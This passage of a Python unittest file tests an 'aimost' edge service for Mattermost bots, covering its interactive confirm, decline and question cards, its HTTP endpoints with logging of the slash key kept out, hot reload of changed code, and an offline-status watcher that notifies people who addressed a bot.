        self.assertTrue(edgecards.unedited(e, self.mm.posts[card["id"]]))
        marks = json.loads(json.dumps(marks))
        marks["1"]["option"] = 2                                        # someone swaps the option of that done mark
        self.plugin_writes(card, marks, edit_at=666666)
        self.assertFalse(edgecards.unedited(e, self.mm.posts[card["id"]]))
        code, r = e.handle_action({"user_id": "UA", "post_id": card["id"], "trigger_id": "T", "context": ctx2})
        self.assertIn("changed by someone other than the edge", r["ephemeral_text"])
        self.assertEqual(len(self.records()), 0)

    def hit_part(self, e, card, part, option):
        return e.handle_action({"user_id": "UA", "post_id": card["id"], "trigger_id": "T",
                                "context": self.part_ctx(card, part, option)})

    def test_the_record_cap_names_the_card_it_forgets(self):
        from aimost import edgecards
        e = self.edge()
        self.card(e, self.confirm_payload())
        first = next(iter(edgecards._load(e)["edits"]))
        old, edgecards.EDITS_KEEP = edgecards.EDITS_KEEP, 1
        try:
            self.card(e, self.confirm_payload(id="d2d2d2d2"), rid="R2")
        finally:
            edgecards.EDITS_KEEP = old
        self.assertTrue(any(first in ln and "edit" in ln for ln in self.lines), self.lines)

    def test_a_question_card_has_decline_and_the_ask_button_follows_the_request(self):
        e = self.edge()
        card = self.card(e, self.ask_payload())
        self.assertIn("🚫 Decline", self.buttons(card))
        self.assertNotIn("❓", self.buttons(card))
        card = self.card(e, self.ask_payload(ask_button=True), rid="R2")
        self.assertIn("❓", self.buttons(card))
        self.assertNotIn("🚫 Decline", self.buttons(self.card(e, self.confirm_payload(), rid="R3")),
                         "a confirmation has Cancel, not Decline")
        self.assertIn("❓", self.buttons(self.card(e, self.confirm_payload(ask_button=True), rid="R4")))

    def test_decline_closes_the_card(self):
        e = self.edge()
        card = self.card(e, self.ask_payload())
        code, _ = self.hit(e, card, "🚫 Decline", user="UB")                       # bob is the addressee
        self.assertEqual(code, 200)
        (rec,) = self.records()
        self.assertEqual((rec["kind"], rec["user_id"], rec["declined"], rec["requester"]), ("answer", "UB", True, "BA"))
        self.assertNotIn("option", rec)
        got = self.mm.posts[card["id"]]
        self.assertIn("🚫 declined — @bob", got["message"])
        self.assertEqual([a for att in got["props"]["attachments"] for a in att.get("actions") or []], [])

    def test_a_non_addressee_cannot_decline(self):
        e = self.edge()
        card = self.card(e, self.ask_payload())
        r = self.hit(e, card, "🚫 Decline", user="UA")[1]                           # alice is not an addressee
        self.assertIn("@bob", r["ephemeral_text"])
        self.assertEqual(self.records(), [])
        self.assertIn("🚫 Decline", self.buttons(self.mm.posts[card["id"]]), "the question stays open")

    def test_the_question_button_records_a_question(self):
        e = self.edge()
        card = self.card(e, self.confirm_payload(ask_button=True))
        self.hit(e, card, "❓")
        dlg = self.mm.requests("POST", "/actions/dialogs/open")[-1][2]["dialog"]
        name = dlg["elements"][0]["name"]
        code, r = e.handle_dialog({"user_id": "UA", "state": dlg["state"], "submission": {name: " which hosts? "}})
        self.assertEqual((code, r), (200, {}))
        (rec,) = self.records()
        self.assertEqual((rec["kind"], rec["text"], rec["user_id"], rec["requester"]), ("question", "which hosts?", "UA", "BA"))
        got = self.mm.posts[card["id"]]
        self.assertIn("✅ Confirm", self.buttons(got), "the card stays open")
        self.assertNotIn("aimost_confirm", got["props"], "a question is not an answer")

    def test_a_confirmer_of_the_asking_role_answers_in_a_dialog(self):
        e = self.edge()
        card = self.card(e, self.ask_payload())
        self.mm.user("UC", "carol")
        self.beat("BA", confirmers=["UC"])
        self.hit(e, card, "✍️ own answer", user="UC")
        dlg = self.mm.requests("POST", "/actions/dialogs/open")[-1][2]["dialog"]
        code, _ = e.handle_dialog({"user_id": "UC", "state": dlg["state"], "submission": {"answer": "later"}})
        self.assertEqual(code, 200)
        self.assertEqual(self.mm.posts[card["id"]]["props"]["aimost_answers"]["1"]["by"], "carol")

    def test_a_confirmer_of_the_asking_role_declines(self):
        e = self.edge()
        card = self.card(e, self.ask_payload())
        self.mm.user("UC", "carol")
        self.beat("BA", confirmers=["UC"])
        code, _ = self.hit(e, card, "🚫 Decline", user="UC")
        self.assertEqual(code, 200)
        (rec,) = self.records()
        self.assertEqual((rec["kind"], rec["user_id"], rec["declined"]), ("answer", "UC", True))
        self.assertIn("🚫 declined — @carol", self.mm.posts[card["id"]]["message"])

    def test_a_confirmer_of_the_asking_role_asks_about_the_card(self):
        e = self.edge()
        card = self.card(e, self.ask_payload(ask_button=True))
        self.mm.user("UC", "carol")
        self.beat("BA", confirmers=["UC"])
        self.hit(e, card, "❓", user="UC")
        dlg = self.mm.requests("POST", "/actions/dialogs/open")[-1][2]["dialog"]
        code, _ = e.handle_dialog({"user_id": "UC", "state": dlg["state"], "submission": {"question": "which?"}})
        self.assertEqual(code, 200)
        (rec,) = self.records()
        self.assertEqual((rec["kind"], rec["text"], rec["user_id"]), ("question", "which?", "UC"))


    # (card-request-out-of-sight) the request goes to the bot's direct message with the edge account
    def place_world(self):
        self.mm.kinds["C"], self.mm.members["C"] = "O", {"BA", "UA", "UB"}
        self.mm.kinds["X"], self.mm.members["X"] = "O", {"UA"}
        dm = self.mm.call("POST", "/channels/direct", ["BA", "uEDGE"])["id"]
        self.mm.post("ROOT", "UA", {}, "the thread", channel="C")
        self.mm.post("ROOTX", "UA", {}, "another", channel="X")
        return dm

    def test_a_request_from_the_edge_dm_is_published_in_its_place(self):
        dm = self.place_world()
        post = self.card(self.edge(), self.confirm_payload(place={"channel_id": "C", "root_id": "ROOT"}), channel=dm)
        self.assertEqual((post["channel_id"], post.get("root_id")), ("C", "ROOT"), "the card is in the place, not the DM")
        self.assertEqual(post["props"]["aimost_card"]["request"], "RQ")

    def test_the_place_must_be_the_bots(self):
        dm = self.place_world()
        e = self.edge()
        cases = [({"channel_id": "X"}, "not a member"), ({"channel_id": "C", "root_id": "ROOTX"}, "not in the place"),
                 (None, "names no place")]
        for n, (place, why) in enumerate(cases):
            payload = self.confirm_payload(**({"place": place} if place else {}))
            self.request(payload, rid=f"RQ{n}", channel=dm)
            self.refused(self.serve(e, f"RQ{n}", channel=dm), why)

    def test_a_request_in_the_place_itself_is_still_served(self):
        self.place_world()
        post = self.card(self.edge(), self.confirm_payload(), channel="C", root="ROOT")
        self.assertEqual((post["channel_id"], post.get("root_id")), ("C", "ROOT"))

class Http(World):
    """The HTTP layer: slash URL keys, unknown paths, the version, and the key kept out of the access log."""

    def test_server(self):
        e = self.edge(EDGE_SECRET="s3", EDGE_LISTEN="127.0.0.1:0")
        srv = edgemod.make_server(e, reload_s=0)
        port = srv.server_address[1]
        t = threading.Thread(target=srv.serve_forever, daemon=True)
        t.start()

        def post(path, data=b""):
            try:
                with urllib.request.urlopen(urllib.request.Request(f"http://127.0.0.1:{port}{path}", data=data)) as r:
                    return r.status, json.loads(r.read())
            except urllib.error.HTTPError as x:
                x.close()
                return x.code, None
        try:
            self.assertEqual(post("/unfollow?k=wrong", b"user_id=UA&text=")[0], 403)
            self.assertEqual(post("/unfollow", b"user_id=UA&text=")[0], 403)
            code, r = post(f"/unfollow?k={e.slash_key('unfollow')}", b"user_id=UA&text=")
            self.assertEqual((code, r["response_type"]), (200, "ephemeral"))
            self.assertIn("No auto-unfollow", r["text"])
            self.assertEqual(post("/nothing", b"{}")[0], 404)
            self.assertEqual(post("/action", b"{}")[0], 403)
            with urllib.request.urlopen(f"http://127.0.0.1:{port}/version") as r:
                v = json.loads(r.read())
                self.assertEqual((v["version"], v["props_prefix"]), (edgemod.__version__, edgemod.names.PREFIX))
            self.assertFalse(any(e.slash_key("unfollow") in ln for ln in self.lines), "slash key not in the log")
            self.assertTrue(any("?k=…" in ln for ln in self.lines))
        finally:
            srv.shutdown()
            srv.server_close()

    def test_handler_error_is_generic(self):
        e = self.edge(EDGE_SECRET="s3")
        self.mm.fail[r"/preferences/aimost_unfollow$"] = 500
        text = self.slash(e, "UA", "", name="unfollow")
        self.assertEqual(text, commands.FAILED)
        self.assertTrue(any("unfollow: command failed: HTTPError" in ln for ln in self.lines))


class Reload(IsolatedTest):
    """A changed package is picked up by re-executing in place; code that does not compile is not run."""

    @unittest.skipIf(os.name == "nt", "re-exec in place is execv, which Windows replaces by a new process (the edge runs "
                                      "in a Linux container)")
    def test_reexec_on_change(self):
        import shutil
        import socket
        import subprocess
        import sys
        import time
        from helpers import SRC
        pkg = self.tmp / "pkg"
        shutil.copytree(os.path.join(SRC, "aimost"), pkg / "aimost", ignore=shutil.ignore_patterns("__pycache__"))
        with socket.socket() as so:
            so.bind(("127.0.0.1", 0))
            port = so.getsockname()[1]
        log = open(self.tmp / "edge.log", "w")
        env = dict(os.environ, PYTHONPATH=str(pkg), EDGE_BOT_TOKEN="t", EDGE_SECRET="s", EDGE_CARD_SECRET="c", EDGE_LISTEN=f"127.0.0.1:{port}",
                   EDGE_RELOAD_S="0.1", EDGE_UNFOLLOW_EVERY_S="0", PYTHONDONTWRITEBYTECODE="1")
        p = subprocess.Popen([sys.executable, "-m", "aimost", "edge", "serve"], env=env, stderr=log, cwd=str(self.tmp))

        def version(want=None, timeout=10.0):
            end, got = time.time() + timeout, None
            while time.time() < end:
                try:
                    with urllib.request.urlopen(f"http://127.0.0.1:{port}/version", timeout=1) as r:
                        got = json.loads(r.read())["version"]
                        if want is None or got == want:
                            return got
                except OSError:
                    pass
                time.sleep(0.05)
            return got

        def set_version(v):
            init = pkg / "aimost" / "__init__.py"
            init.write_text(init.read_text().split("__version__")[0] + f'__version__ = "{v}"\n')
        try:
            first = version()
            self.assertEqual(first, edgemod.__version__)
            set_version("9.9.9")
            self.assertEqual(version("9.9.9"), "9.9.9")
            self.assertIsNone(p.poll(), "the same process (execv)")
            ed = pkg / "aimost" / "edge.py"
            good = ed.read_text()
            ed.write_text(good + "\ndef broken(:\n")
            set_version("9.9.10")
            time.sleep(0.6)
            self.assertEqual(version(), "9.9.9", "broken code is not run")
            ed.write_text(good)
            self.assertEqual(version("9.9.10"), "9.9.10", "fixed code is run")
        finally:
            p.terminate()
            p.wait(5)
            log.close()
        text = (self.tmp / "edge.log").read_text()
        self.assertEqual(text.count("does not compile"), 1, text)
        self.assertEqual(text.count("re-executing"), 2, text)


class Offline(World):
    """The offline watcher (status + bot-hours specs): stale heartbeat → ⚫/🌙 on the bot and one line to every
    person who addressed it."""

    def setUp(self):
        super().setUp()
        self.mm.teams = {"BA": [{"id": "T"}]}
        self.mm.channels_of = {"BA": [{"id": "C1", "type": "D"}, {"id": "C2", "type": "O"}]}
        self.e = self.edge(EDGE_DATA=str(self.tmp / "data"))
        self.w = offline.Watcher(self.e, every_s=9999)

    def beat(self, uid, age_s, hrs=None, tz=None):
        self.mm.prefs[(uid, heartbeat.CATEGORY)] = {heartbeat.NAME: heartbeat.value(
            "deployer", "idle", now_ms=int((time.time() - age_s) * 1000), hours=hrs,
            tz=hours.tz_minutes() if tz is None else tz)}

    def test_status_text(self):
        now = time.time()
        hb = heartbeat.parse(heartbeat.value("d", "idle", now_ms=int((now - 400) * 1000), tz=hours.tz_minutes()))
        e, t, when = offline.offline_status(hb, now=now)
        self.assertEqual(e, "black_circle")
        self.assertTrue(t.startswith("bridge offline since "))
        nxt = int((now + 3600) * 1000)
        hb = heartbeat.parse(heartbeat.value("d", "idle", now_ms=int((now - 400) * 1000), hours={"open": False,
                         "next_open": nxt, "until": None}, tz=hours.tz_minutes()))
        e, t, _ = offline.offline_status(hb, now=now)
        self.assertEqual((e, t.split()[0]), ("crescent_moon", "until"))
        hb = heartbeat.parse(heartbeat.value("d", "idle", now_ms=int((now - 400) * 1000),
                                             hours={"open": False, "next_open": int((now - 60) * 1000), "until": None},
                                             tz=hours.tz_minutes()))
        self.assertEqual(offline.offline_status(hb, now=now)[0], "black_circle",
                         "the opening time has passed — offline explains it better than a stale schedule")

    def test_round_marks_bot_and_answers_people(self):
        now = time.time()
        self.beat("BA", 400)
        ms = lambda s: int((now - s) * 1000)
        self.mm.post("P1", "UH", channel="C1", message="hello?", create_at=ms(100))            # direct
        self.mm.post("P2", "UH", channel="C2", message="not to me", create_at=ms(100))          # nobody addressed
        self.mm.post("P3", "BA", channel="C1", message="my own post", create_at=ms(50))         # the bot's own
        self.mm.post("P4", "UH", channel="C2", message="@alice-deployer look", create_at=ms(50))
        self.mm.post("P5", "UH", channel="C2", message="@alice-deployer long ago", create_at=ms(100000))
        self.mm.post("P6", "UH", channel="C2", message="in your thread", root="PA", create_at=ms(50))
        self.w.run(now=now)
        cs = json.loads(self.mm.users["BA"]["props"]["customStatus"])
        self.assertEqual(cs["emoji"], "black_circle")
        self.assertEqual(len(self.mm.ephemeral), 3, "direct, mention and a thread reply — not the rest")
        self.assertEqual({b["user_id"] for b in self.mm.ephemeral}, {"UH"})
        self.assertTrue(all("alice's bridge is offline since" in b["post"]["message"] for b in self.mm.ephemeral))
        self.assertTrue(all("root_id" in b["post"] for b in self.mm.ephemeral))
        self.w.run(now=now + 10)
        self.assertEqual(len(self.mm.ephemeral), 3, "nobody is answered twice")
        self.assertTrue((self.tmp / "data" / "offline-replied.json").exists())
        # the bridge is back: the watcher hands the status over to it (the bridge rewrites it once)
        self.beat("BA", 5)
        self.mm.users["BA"]["props"].pop("customStatus")
        self.mm.ephemeral.clear()
        self.w.run(now=now + 20)
        self.assertNotIn("customStatus", self.mm.users["BA"]["props"])
        self.assertEqual(self.mm.ephemeral, [])

    def test_closed_hours_say_until(self):
        now = time.time()
        self.beat("BA", 400, hrs={"open": False, "next_open": int((now + 3600) * 1000), "until": None})
        self.mm.post("P1", "UH", channel="C1", message="evening", create_at=int((now - 100) * 1000))
        self.w.run(now=now)
        self.assertEqual(json.loads(self.mm.users["BA"]["props"]["customStatus"])["emoji"], "crescent_moon")
        self.assertIn("outside working hours — the role answers from", self.mm.ephemeral[0]["post"]["message"])


if __name__ == "__main__":
    import unittest
    unittest.main()
